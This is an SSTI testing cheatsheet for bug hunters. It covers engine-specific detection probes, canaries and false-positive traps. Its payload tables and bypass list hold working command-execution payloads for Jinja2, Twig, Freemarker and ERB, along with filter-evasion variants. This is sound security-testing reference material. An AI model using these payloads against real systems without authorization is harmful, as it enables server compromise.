<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# SSTI payload cheatsheet

## When to use

Use this when user input is rendered server-side by a template engine: profile and display names, email templates, invoices, PDFs, template editors, search results, and error pages. The signal is engine syntax evaluating instead of printing literally, for example `{{7*7}}` returning 49. Generated emails and documents are common sinks because the same pipeline that renders the page also renders them.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| Jinja2 (Python) | `{{7*7}}`, `{{7*'7'}}` | 49, then 7777777 from string repetition |
| Twig (PHP) | `{{7*7}}`, `{{7*'7'}}` | 49, then 49 from numeric coercion |
| Freemarker or Velocity (Java) | `${7*7}`, `#{7*7}` | 49 while `{{7*7}}` stays literal |
| Thymeleaf (Java) | `${7*7}`, `*{7*7}` | 49 |
| ERB (Ruby) | `<%= 7*7 %>` | 49 |
| Mako or Tornado (Python) | `${7*7}` | 49 |
| Smarty (PHP) | `{7*7}` | 49 |
| Email or PDF sink | same probes in name or template fields | evaluated output in mail body or PDF text |

## Canary

Use two odd operands so coincidence is unlikely, for example `{{73918*3}}` expecting 221754, or a unique string `{{'bf73918'}}`. Baseline the page first. For blind engines, pair a valid expression with a syntax-error twin and compare responses; use at least two pairs before believing a difference.

## Minimal payloads

| Goal | Payload |
|---|---|
| Universal error probe | `${{<%[%'"}}%\.` |
| Arithmetic detection | `{{73918*3}}` |
| Jinja2 versus Twig | `{{7*'7'}}` |
| Jinja2 command | `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` |
| Jinja2 subclass walk | `{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()}}` |
| Twig command | `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}` |
| Freemarker command | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| ERB command | ``<%= `id` %>`` |

## Encoding and bypasses

- Filtered dots and underscores: `{{request|attr('application')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}`.
- Keyword filters: split names with `|join`, `~`, or `{%print(...)%}`.
- Exposed filters: enumerate with `{{self}}` and try engine filters such as `|popen` where present.
- Length caps: stage the payload, dump `{{[].__class__.__base__.__subclasses__()}}`, then select the index.
- Encoding layers: double URL encoding or JSON escaping when the input is decoded once before the template.
- Freemarker: `${7*7}` versus `{{7*7}}` distinguishes it from Jinja2; use `?new()` and `?api`.
- Sandbox probes: if arithmetic works but runtime access errors, the engine is sandboxed; try an escape only within the authorized scope.

## Confirmation

Command output such as `uid=...` in the response, email, or PDF is the proof; for blind engines require an OOB callback from the executed command. Arithmetic alone is detection, not impact. Control: the same payload with a syntax error or unmatched delimiter, plus a second benign expression; only the valid expression should evaluate.

## False positives and traps

- Input echoed literally with no evaluation; that is not SSTI.
- Client-side templates (Angular, Vue) evaluate in your browser only; that is CSTI or XSS, not server-side.
- The page prints sample math or a template example; use odd operands and a baseline.
- A sandboxed engine evaluates arithmetic but blocks the runtime; report Medium SSTI, not RCE.
- Output belongs to another render or a cache; correlate timing and the canary.
- A length-limited field truncates the payload; use staged probes instead of concluding it is blocked.

## Write-back

```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

Use `--class ssti` for this sheet. New endpoint: `hx op add --method POST --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class ssti --asset ...` then `hx report new --finding <F-ID>`.

Authorized, in-scope targets only. Keep the proof minimal, do not bulk-extract data, and redact cookies, tokens, and third-party PII from evidence.
